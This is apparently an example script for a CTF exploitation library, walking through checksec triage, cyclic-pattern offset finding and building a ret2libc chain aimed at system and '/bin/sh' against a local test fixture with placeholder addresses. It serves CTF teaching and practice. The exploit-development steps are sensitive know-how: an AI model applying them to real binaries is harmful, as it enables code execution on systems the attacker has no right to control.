#!/usr/bin/env python3
"""
Worked example: a typical pwn-CTF workflow using zerokit's library API.

1. Triage the target binary's mitigations.
2. Build a cyclic pattern to find the overflow offset into the saved
   return address (you'd normally send this to the target and observe
   the crash in gdb/pwndbg, then feed the crashing value back in step 3).
3. Recover the offset from the crash value.
4. Sketch a ret2libc chain once you have the needed addresses.
"""
from zerokit import cyclic, elf, rop

TARGET = "tests/fixtures/sample_noprotect"


def main() -> None:
    report = elf.checksec(TARGET)
    print(report)
    print()

    pattern = cyclic.cyclic(200)
    print(f"send this {len(pattern)}-byte pattern as input, then check EIP/RIP in gdb:")
    print(pattern)
    print()

    # Suppose the crash showed RIP = 0x6161616b ("aaak" truncated as needed)
    crash_value = 0x6161616B
    offset = cyclic.cyclic_find(crash_value)
    print(f"return address is overwritten at offset {offset}")
    print()

    # Once you have a libc leak and gadget addresses (from `zerokit gadgets`
    # or a dedicated disassembler), sketch the final chain:
    chain = rop.ret2libc_chain(
        pop_rdi_ret=0x401234,
        bin_sh_addr=0x401337,
        system_addr=0x7F0000000000 + 0x52290,  # libc_base + system offset
        pad_before=offset,
    )
    print(f"ret2libc chain ({len(chain)} bytes):")
    print(chain)


if __name__ == "__main__":
    main()
